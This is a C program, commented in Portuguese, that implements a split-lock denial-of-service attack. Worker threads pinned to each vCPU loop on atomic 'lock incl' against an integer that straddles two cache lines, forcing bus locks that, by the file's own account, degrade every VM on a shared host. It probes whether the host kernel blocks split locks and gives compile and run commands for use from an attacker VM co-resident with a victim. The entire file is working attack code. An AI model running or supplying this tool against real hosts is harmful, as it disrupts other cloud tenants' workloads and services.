/* ============================================================================
 * splitlock.c - Ataque de split lock (contenção do barramento de memória)
 *
 * Cada thread executa continuamente a instrução atômica "lock incl" sobre um
 * inteiro de 4 bytes posicionado no byte 62 de um buffer alinhado em 64 bytes,
 * de modo que o dado atravesse a fronteira entre duas linhas de cache. Para
 * manter a atomicidade, o processador bloqueia o barramento de memória a cada
 * instrução, degradando todas as VMs do mesmo host.
 *
 * Antes de iniciar, o programa executa uma sondagem: se o núcleo estiver
 * configurado para bloquear split locks (split_lock_detect=fatal), o processo
 * recebe SIGBUS e o programa encerra informando que o host bloqueia o ataque.
 *
 * Local de execução: na VM atacante, co-residente com a VM vítima.
 * Compilar:  gcc -O2 -pthread -o splitlock splitlock.c
 * Executar:  ./splitlock -t <threads> -d <segundos>
 *            sem -t, usa uma thread por vCPU; sem -d, roda até Ctrl+C.
 * ========================================================================== */
#define _GNU_SOURCE
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <pthread.h>
#include <sched.h>
#include <unistd.h>
#include <signal.h>
#include <setjmp.h>
#include <getopt.h>

static volatile sig_atomic_t running = 1;
static void handle_stop(int sig) { (void)sig; running = 0; }

typedef struct { int cpu; uint64_t iters; } targ_t;

static void pin_to_cpu(int cpu) {
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static inline void split_lock_once(volatile uint32_t *p) {
    __asm__ __volatile__("lock incl (%0)" :: "r"(p) : "memory");
}

static sigjmp_buf probe_env;
static void probe_sigbus(int sig) { (void)sig; siglongjmp(probe_env, 1); }

static int split_lock_permitido(void) {
    struct sigaction sa, old;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = probe_sigbus;
    sigaction(SIGBUS, &sa, &old);
    unsigned char *buf = NULL;
    if (posix_memalign((void **)&buf, 64, 128) != 0) return -1;
    memset(buf, 0, 128);
    volatile uint32_t *straddle = (volatile uint32_t *)(buf + 62);
    int ok = 1;
    if (sigsetjmp(probe_env, 1) == 0)
        split_lock_once(straddle);
    else
        ok = 0;
    sigaction(SIGBUS, &old, NULL);
    free(buf);
    return ok;
}

static void *worker(void *arg) {
    targ_t *t = (targ_t *)arg;
    pin_to_cpu(t->cpu);
    unsigned char *buf = NULL;
    if (posix_memalign((void **)&buf, 64, 128) != 0) return NULL;
    memset(buf, 0, 128);
    volatile uint32_t *straddle = (volatile uint32_t *)(buf + 62);
    uint64_t n = 0;
    while (running) { split_lock_once(straddle); n++; }
    t->iters = n;
    free(buf);
    return NULL;
}

int main(int argc, char **argv) {
    int nthreads = 0; long dur = 0; int opt;
    while ((opt = getopt(argc, argv, "t:d:")) != -1) {
        if (opt == 't') nthreads = atoi(optarg);
        else if (opt == 'd') dur = atol(optarg);
        else { fprintf(stderr, "uso: %s -t <threads> -d <segundos>\n", argv[0]); return 1; }
    }
    if (nthreads <= 0) nthreads = (int)sysconf(_SC_NPROCESSORS_ONLN);
    signal(SIGINT, handle_stop);
    signal(SIGTERM, handle_stop);

    printf("[probe] verificando se o host permite split lock...\n");
    int perm = split_lock_permitido();
    if (perm == 0) {
        printf("[probe] SIGBUS: split_lock_detect provavelmente em 'fatal'. "
               "O host BLOQUEIA o split lock.\n");
        return 2;
    } else if (perm < 0) {
        printf("[probe] erro ao alocar buffer\n"); return 3;
    }
    printf("[probe] ok, split lock permitido. Iniciando %d thread(s)%s.\n",
           nthreads, dur ? "" : " (Ctrl-C para parar)");

    pthread_t *th = calloc(nthreads, sizeof(pthread_t));
    targ_t *ta = calloc(nthreads, sizeof(targ_t));
    for (int i = 0; i < nthreads; i++) {
        ta[i].cpu = i % (int)sysconf(_SC_NPROCESSORS_ONLN);
        pthread_create(&th[i], NULL, worker, &ta[i]);
    }
    if (dur > 0) { for (long s = 0; s < dur && running; s++) sleep(1); running = 0; }
    else { while (running) sleep(1); }

    uint64_t total = 0;
    for (int i = 0; i < nthreads; i++) { pthread_join(th[i], NULL); total += ta[i].iters; }
    printf("[fim] total de operacoes: %llu\n", (unsigned long long)total);
    free(th); free(ta);
    return 0;
}
